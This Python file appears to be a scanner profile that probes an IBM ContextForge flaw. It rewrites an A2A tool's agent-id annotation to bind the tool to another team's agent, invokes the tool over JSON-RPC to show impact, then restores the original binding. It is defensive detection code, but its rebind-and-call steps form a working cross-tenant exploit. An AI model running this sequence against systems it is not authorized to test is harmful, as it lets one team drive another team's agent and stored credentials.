"""IBM ContextForge (CVE-2026-133123): an A2A tool's agent binding is rewritten across teams.

An A2A tool carries the id of the agent it speaks for in ``annotations.a2a_agent_id``. The gateway
reads that id when the tool is called and drives whatever agent it names, using that agent's own
endpoint and stored credential. Writing the annotation block back with the id it already holds is
accepted; writing it back with another team's agent id is the probe, and the two writes differ only
in whose team the named agent belongs to. Calling the tool afterwards is the impact: the other
team's agent answers a caller that cannot even read it.

The probe leaves the tool bound to the other team's agent, so the profile declares ``rebinds`` and
the engine restores the original binding afterwards.
"""

from __future__ import annotations

from collections.abc import Mapping
from typing import Any

import httpx

from hopscope.scan.findings import Severity
from hopscope.scan.profiles.base import Credential, Outcome, Resource, call_json

AGENTS_PATH = "/v1/a2a"
TOOLS_PATH = "/v1/tools"
RPC_PATH = "/rpc"


EMPTY: dict[str, Any] = {"string": "hopscope", "integer": 0, "number": 0, "boolean": False,
                         "array": [], "object": {}}


def _arguments(schema: Any) -> dict[str, Any]:
    """Fill the tool's required fields from its own schema, so the call tests authorization only.

    A call that leaves a required field out is refused for being malformed, and a refusal like that
    says nothing about who may reach the agent. The product states its own value for each field, so
    the profile sends that rather than inventing one.
    """
    if not isinstance(schema, Mapping):
        return {}
    properties, required = schema.get("properties"), schema.get("required")
    if not isinstance(properties, Mapping) or not isinstance(required, list):
        return {}
    out: dict[str, Any] = {}
    for key in required:
        if not isinstance(key, str):
            continue
        spec = properties.get(key)
        spec = spec if isinstance(spec, Mapping) else {}
        out[key] = spec["default"] if "default" in spec else EMPTY.get(str(spec.get("type")), "hopscope")
    return out


def _resource(doc: Mapping[str, Any]) -> Resource | None:
    agent_id = doc.get("id")
    if not isinstance(agent_id, str):
        return None
    team = doc.get("teamId")
    if not isinstance(team, str):
        team = doc.get("team_id")
    name = doc.get("name")
    visibility = doc.get("visibility")
    slug = doc.get("slug")
    return Resource(
        agent_id,
        team if isinstance(team, str) else None,
        name if isinstance(name, str) else agent_id,
        {"visibility": visibility if isinstance(visibility, str) else "unknown",
         "slug": slug if isinstance(slug, str) else None},
    )


class ContextForgeA2A:
    name = "contextforge-a2a"
    rule = "HSS007"
    severity = Severity.HIGH
    operations = ("rebind",)
    effects: frozenset[str] = frozenset({"rebinds"})
    scope_noun = "team"
    resource_noun = "agent"

    def _tools(self, client: httpx.Client, base: str,
               cred: Credential) -> tuple[Mapping[str, Any], ...]:
        out = call_json(client, "GET", base + TOOLS_PATH, cred.secret)
        if out.status != 200 or not isinstance(out.body, list):
            return ()
        return tuple(t for t in out.body if isinstance(t, Mapping))

    def _carrier(self, client: httpx.Client, base: str,
                 cred: Credential) -> Mapping[str, Any] | None:
        """The A2A tool this credential will rewrite: its own, picked the same way every run."""
        found = [t for t in self._tools(client, base, cred)
                 if t.get("integrationType") == "A2A"
                 and isinstance(t.get("id"), str)
                 and isinstance(t.get("annotations"), Mapping)
                 and isinstance(t["annotations"].get("a2a_agent_id"), str)]
        found.sort(key=lambda t: str(t["id"]))
        return found[0] if found else None

    def preflight(self, client: httpx.Client, base: str, cred: Credential) -> str | None:
        """The tool about to be rewritten has to start out bound to an agent of its own team.

        A carrier already pointing somewhere else makes the probe idempotent, and a write that
        changes nothing is answered the same way by a gateway that enforces scope and one that does
        not. Nothing could be concluded from it, so the credential reports that instead.
        """
        carrier = self._carrier(client, base, cred)
        if carrier is None:
            return ("this credential sees no A2A tool carrying an agent id, so there is no binding "
                    "it could rewrite")
        bound = str(carrier["annotations"]["a2a_agent_id"])
        _, agents = self.enumerate(client, base, cred)
        target = next((a for a in agents if a.id == bound), None)
        if target is None:
            return (f"the A2A tool this credential would rewrite is bound to an {self.resource_noun} "
                    f"it cannot read ({bound}), so rewriting it would prove nothing")
        if target.scope is not None and cred.scopes and target.scope not in cred.scopes:
            return (f"the A2A tool this credential would rewrite is already bound to an "
                    f"{self.resource_noun} of {self.scope_noun} {target.scope}, outside its own "
                    f"scope, so rewriting it would prove nothing")
        return None

    def enumerate(self, client: httpx.Client, base: str,
                  cred: Credential) -> tuple[int | None, tuple[Resource, ...]]:
        out = call_json(client, "GET", base + AGENTS_PATH, cred.secret)
        if out.status != 200 or not isinstance(out.body, list):
            return out.status, ()
        found = (_resource(a) for a in out.body if isinstance(a, Mapping))
        return out.status, tuple(r for r in found if r is not None)

    def target_url(self, base: str, op: str, resource: Resource) -> str:
        return base + TOOLS_PATH

    def _rebind(self, client: httpx.Client, base: str, cred: Credential,
                carrier: Mapping[str, Any], agent_id: str) -> Outcome:
        url = f"{base}{TOOLS_PATH}/{carrier['id']}"
        annotations = dict(carrier["annotations"])
        annotations["a2a_agent_id"] = agent_id
        return call_json(client, "PUT", url, cred.secret, {"annotations": annotations})

    def control_positive(self, client: httpx.Client, base: str, cred: Credential, op: str,
                         resource: Resource) -> Outcome:
        """The same write the probe makes, naming the agent the tool is already bound to.

        It has to be the binding the tool already holds rather than another agent of the
        credential's own team: a gateway that forbids rebinding outright refuses both, and then a
        refused probe says nothing about scope.
        """
        carrier = self._carrier(client, base, cred)
        if carrier is None:
            return Outcome(None, None, base + TOOLS_PATH)
        return self._rebind(client, base, cred, carrier,
                            str(carrier["annotations"]["a2a_agent_id"]))

    def control_negative(self, client: httpx.Client, base: str, cred: Credential, op: str,
                         resource: Resource) -> Outcome | None:
        return call_json(client, "GET", f"{base}{AGENTS_PATH}/{resource.id}", cred.secret)

    def probe(self, client: httpx.Client, base: str, cred: Credential, op: str,
              resource: Resource) -> Outcome:
        carrier = self._carrier(client, base, cred)
        if carrier is None:
            return Outcome(None, None, base + TOOLS_PATH)
        return self._rebind(client, base, cred, carrier, resource.id)

    def impact(self, client: httpx.Client, base: str, cred: Credential, resource: Resource,
               probe: Outcome) -> Outcome | None:
        carrier = self._carrier(client, base, cred)
        if carrier is None or not isinstance(carrier.get("name"), str):
            return None
        return call_json(client, "POST", base + RPC_PATH, cred.secret,
                         {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                          "params": {"name": carrier["name"],
                                     "arguments": _arguments(carrier.get("inputSchema"))}})

    def _original_agent(self, client: httpx.Client, base: str, cred: Credential,
                        carrier: Mapping[str, Any]) -> str | None:
        """Which agent the tool was bound to before the probe, read back from the product.

        The gateway keeps the link both ways: the agent names its tool, and an auto-created tool is
        named after the agent's slug. Either direction answers it, so nothing has to be remembered
        between calls.
        """
        out = call_json(client, "GET", base + AGENTS_PATH, cred.secret)
        if out.status != 200 or not isinstance(out.body, list):
            return None
        agents = [a for a in out.body if isinstance(a, Mapping) and isinstance(a.get("id"), str)]
        for agent in agents:
            back = agent.get("toolId")
            if not isinstance(back, str):
                back = agent.get("tool_id")
            if isinstance(back, str) and back == carrier.get("id"):
                return str(agent["id"])
        original_name = carrier.get("originalName")
        for agent in agents:
            slug = agent.get("slug")
            if isinstance(slug, str) and original_name == f"a2a_{slug}":
                return str(agent["id"])
        return None

    def revoke(self, client: httpx.Client, base: str, cred: Credential,
               probe: Outcome) -> Outcome | None:
        carrier = self._carrier(client, base, cred)
        if carrier is None:
            return None
        original = self._original_agent(client, base, cred, carrier)
        if original is None:
            return Outcome(None, None, f"{base}{TOOLS_PATH}/{carrier['id']}")
        return self._rebind(client, base, cred, carrier, original)

    def succeeded(self, outcome: Outcome) -> bool:
        """A JSON-RPC reply carries its refusal in the body, so the status alone cannot say."""
        if outcome.status is None or not 200 <= outcome.status < 300:
            return False
        body = outcome.body
        if isinstance(body, Mapping):
            if body.get("error") is not None:
                return False
            result = body.get("result")
            if isinstance(result, Mapping) and result.get("isError") is True:
                return False
        return True

    def resource_to_dict(self, resource: Resource) -> dict[str, Any]:
        return {"id": resource.id, "name": resource.name, "team_id": resource.scope,
                "visibility": resource.payload["visibility"]}


CONTEXTFORGE_A2A = ContextForgeA2A()
